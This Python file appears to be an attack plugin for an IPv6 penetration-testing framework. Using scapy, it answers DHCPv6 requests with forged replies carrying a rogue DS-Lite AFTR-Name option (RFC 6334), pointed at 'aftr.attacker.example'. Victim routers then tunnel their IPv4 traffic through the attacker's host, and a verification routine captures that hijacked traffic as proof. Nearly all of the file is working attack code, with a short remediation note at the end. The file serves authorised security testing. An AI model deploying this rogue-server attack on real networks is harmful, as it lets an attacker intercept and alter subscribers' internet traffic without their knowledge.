"""Rogue DS-Lite AFTR provisioning via a forged DHCPv6 AFTR-Name option (survey 5, RFC 6334).

Root cause: a DS-Lite B4 learns the IPv6 address/FQDN of its softwire concentrator (the
AFTR) through DHCPv6 - OPTION_AFTR_NAME, option code 64 (RFC 6334). That option is carried
in the same unauthenticated DHCPv6 exchange as every other parameter (RFC 8415 Sec 22 calls
DHCPv6 spoofing "inherently an insider threat"), and the B4 has no way to tell a legitimate
AFTR name from an attacker's. A rogue server on the access segment that answers the B4's
Solicit / Request / Information-Request with a Preference-255 message carrying its *own*
AFTR FQDN makes the B4 build its IPv4-in-IPv6 softwire to the attacker instead of the
provider's AFTR. Every bit of the customer's IPv4 traffic is then encapsulated to, and
decapsulated/NAT44'd by, the attacker - a complete man-in-the-middle of the subscriber's
IPv4-as-a-service, invisible at the IPv4 layer.

This is distinct from ``dhcpv6-rogue-server`` (which fights over DNS/address config): here
the lever is the DS-Lite-specific AFTR-Name option, and the prize is the softwire endpoint.

Reactive: the engine sniffs client->server DHCPv6; we answer with an Advertise (to a
Solicit) or a Reply (to a Request / Renew / Information-Request) carrying the rogue
OPTION_AFTR_NAME. ``synthetic_trigger`` lets a dry-run preview the forged Reply.
"""
from __future__ import annotations

from scapy.layers.inet import UDP
from scapy.layers.inet6 import IPv6
from scapy.layers.l2 import Ether
from scapy.layers.dhcp6 import (
    DHCP6_Advertise,
    DHCP6_InfoRequest,
    DHCP6_Reply,
    DHCP6_Request,
    DHCP6_Solicit,
    DHCP6OptClientId,
    DHCP6OptIAAddress,
    DHCP6OptIA_NA,
    DHCP6OptPref,
    DHCP6OptServerId,
    DUID_LL,
)

try:  # Renew is present in modern scapy
    from scapy.layers.dhcp6 import DHCP6_Renew
except Exception:  # pragma: no cover
    DHCP6_Renew = None

from ptjanus6.core import wire
from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption

ALL_DHCP = "ff02::1:2"          # All_DHCP_Relay_Agents_and_Servers
SERVER_PORT = 547
CLIENT_PORT = 546


class DSLiteAFTRNameSpoof(AttackPlugin):
    id = "dslite-aftr-name-spoof"
    name = "DS-Lite rogue AFTR-Name (softwire hijack)"
    category = "dslite"
    aliases = ("aftr-name-spoof", "aftr-spoof", "dslite-provision-spoof")
    description = (
        "Answer a B4's DHCPv6 with a Preference-255 message carrying a forged "
        "OPTION_AFTR_NAME (RFC 6334, opt 64) so the B4 builds its DS-Lite softwire to the "
        "attacker's AFTR - a full man-in-the-middle of the subscriber's IPv4 service."
    )
    survey_ref = "5"
    rfc_refs = ("RFC 6334", "RFC 6333 Sec 5", "RFC 8415 Sec 22", "RFC 8415 Sec 18.2.9",
                "RFC 7610", "RFC 9915")
    severity = "high"
    reactive = True
    dangerous = True
    requires_root = True
    efficacy = (
        "High where DHCPv6-Shield (RFC 7610) / SAVI are absent and the forged AFTR FQDN "
        "resolves to an attacker-reachable address; a B4 must (re)provision during the window."
    )

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("aftr-name", "rogue AFTR FQDN to advertise (RFC 6334 opt 64)",
                         default="aftr.attacker.example"),
            PluginOption("preference", "DHCPv6 server preference (255 wins immediately)",
                         default=255, type=int),
            PluginOption("offer", "IPv6 address to lease when the B4 asks statefully "
                                  "(ignored for Information-Request)",
                         default="2001:db8:dead::b4"),
            PluginOption("lease", "also hand out an IA_NA address (stateful B4)",
                         default=True, type=bool),
        ]

    def sniff_filter(self, ctx: AttackContext) -> str:
        return f"udp and dst port {SERVER_PORT}"

    # -------------------------------------------------- reactive reply construction
    def _reply_for(self, ctx: AttackContext, trigger):
        is_solicit = trigger.haslayer(DHCP6_Solicit)
        is_inforeq = trigger.haslayer(DHCP6_InfoRequest)
        is_reqlike = trigger.haslayer(DHCP6_Request) or (
            DHCP6_Renew is not None and trigger.haslayer(DHCP6_Renew)
        )
        if not (is_solicit or is_inforeq or is_reqlike):
            return None

        msg = (trigger.getlayer(DHCP6_Solicit) or trigger.getlayer(DHCP6_Request)
               or trigger.getlayer(DHCP6_InfoRequest))
        if msg is None and DHCP6_Renew is not None:
            msg = trigger.getlayer(DHCP6_Renew)
        trid = getattr(msg, "trid", 0) if msg is not None else 0

        client_ip = trigger[IPv6].src if trigger.haslayer(IPv6) else "fe80::2"
        client_mac = trigger[Ether].src if trigger.haslayer(Ether) else "02:00:00:00:00:02"
        client_duid = (trigger[DHCP6OptClientId].duid
                       if trigger.haslayer(DHCP6OptClientId) else None)
        iaid = trigger[DHCP6OptIA_NA].iaid if trigger.haslayer(DHCP6OptIA_NA) else 0

        # A Solicit is answered with an Advertise only if it is NOT a Rapid-Commit
        # exchange; an Information-Request and a Request/Renew are answered with a Reply.
        reply_cls = DHCP6_Advertise if is_solicit else DHCP6_Reply
        payload = reply_cls(trid=trid)
        payload /= DHCP6OptServerId(duid=DUID_LL(lladdr=ctx.src_mac))
        if client_duid is not None:
            payload /= DHCP6OptClientId(duid=client_duid)
        # Stateful lease (not meaningful for a stateless Information-Request).
        if bool(ctx.opt("lease", True)) and not is_inforeq:
            payload /= DHCP6OptIA_NA(
                iaid=iaid, T1=200, T2=300,
                ianaopts=[DHCP6OptIAAddress(addr=ctx.opt("offer", "2001:db8:dead::b4"),
                                            preflft=375, validlft=600)],
            )
        payload /= DHCP6OptPref(prefval=int(ctx.opt("preference", 255)))
        # The payload: the DS-Lite-specific AFTR-Name option (RFC 6334).
        payload /= wire.aftr_name_option(ctx.opt("aftr-name", "aftr.attacker.example"))

        eth = Ether(src=ctx.src_mac, dst=client_mac)
        return (eth / IPv6(src=ctx.src_ip, dst=client_ip)
                / UDP(sport=SERVER_PORT, dport=CLIENT_PORT) / payload)

    def respond(self, ctx: AttackContext, trigger) -> list:
        if trigger is None:
            return []
        reply = self._reply_for(ctx, trigger)
        return [reply] if reply is not None else []

    def synthetic_trigger(self, ctx: AttackContext):
        """A representative B4 Information-Request (RFC 6334: the B4 asks for opt 64) so a
        dry-run can preview the forged Reply."""
        return (Ether(src="02:00:00:00:00:b4", dst=wire.ipv6_multicast_mac(ALL_DHCP))
                / IPv6(src="fe80::b4", dst=ALL_DHCP, hlim=1)
                / UDP(sport=CLIENT_PORT, dport=SERVER_PORT)
                / DHCP6_InfoRequest(trid=0x5a5a5a)
                / DHCP6OptClientId(duid=DUID_LL(lladdr="02:00:00:00:00:b4")))

    # -------------------------------------------------- attacker-observable verification
    def verify_filter(self, ctx: AttackContext) -> str | None:
        """Success signal: the victim B4's IPv4-in-IPv6 softwire traffic now arrives here.

        On an isolated access segment this is exactly the re-homed DS-Lite softwire (outer
        IPv6, next-header 4) - traffic only an attacker that won the AFTR-Name gets to see.
        """
        return "ip6 proto 4"

    def verify(self, ctx: AttackContext, observed: list) -> list[dict]:
        from scapy.layers.inet import IP
        from scapy.layers.inet6 import IPv6

        softwires = []
        for pkt in observed:
            try:
                if pkt.haslayer(IPv6) and pkt.haslayer(IP):
                    outer = pkt[IPv6]
                    inner = pkt[IP]
                    softwires.append((outer.src, outer.dst, inner.src, inner.dst))
            except Exception:
                continue
        if not softwires:
            return []
        b4s = sorted({s[0] for s in softwires})
        sample = softwires[0]
        return [{
            "type": "dslite-softwire-hijack",
            "title": "B4 re-homed its DS-Lite softwire to the attacker",
            "severity": "high",
            "vantage": "observable",
            "rfc": "RFC 6334; RFC 6333 Sec 5",
            "detail": (
                f"{len(b4s)} victim B4(s) ({', '.join(b4s)}) built their IPv4-in-IPv6 "
                "softwire to this host after the forged AFTR-Name, so their IPv4 service is "
                "now carried through the attacker's AFTR (RFC 6333 man-in-the-middle)."
            ),
            "evidence": (
                f"{len(softwires)} encapsulated IPv4 packet(s) captured; e.g. outer "
                f"{sample[0]} -> {sample[1]} carrying inner {sample[2]} -> {sample[3]}"
            ),
            "remediation": self.remediation(),
        }]

    def remediation(self) -> str:
        return (
            "Deploy DHCPv6-Shield (RFC 7610 / BCP 199) so the access switch drops "
            "server-sourced DHCPv6 (UDP 547 from clients) except on the trusted uplink "
            "port, and SAVI-DHCP (RFC 7513). Provision the AFTR name over a trusted path "
            "and, where possible, pin/validate it; prefer an AFTR reachable only through "
            "the provider's own routing so a rogue FQDN cannot resolve to an attacker."
        )
